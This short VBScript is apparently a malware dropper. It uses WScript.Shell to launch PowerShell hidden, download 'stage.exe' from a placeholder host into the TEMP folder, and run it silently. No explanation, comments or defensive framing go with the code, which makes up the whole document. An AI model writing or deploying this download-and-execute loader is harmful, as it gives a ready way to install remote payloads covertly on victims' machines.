Set sh = CreateObject("WScript.Shell")
sh.Run "powershell -c iwr https://example.invalid/stage.exe -OutFile $env:TEMP\stage.exe", 0, True
sh.Run "%TEMP%\stage.exe", 0, False
